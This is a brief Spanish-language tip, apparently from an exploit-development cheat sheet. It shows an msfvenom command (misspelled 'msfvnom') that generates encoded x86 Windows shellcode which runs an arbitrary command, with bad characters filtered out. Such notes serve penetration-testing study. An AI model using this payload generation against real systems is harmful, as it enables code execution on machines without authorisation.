-----

Para poder ejecutar el comando que quieras tienes que utilizar msfvenom y especificar el comando de la siguiente manera 

	msfvnom -p windows/exec CMD="comando" --platform windows -a x86 -f c -e x86/shikata_ga_nai -b badchars 

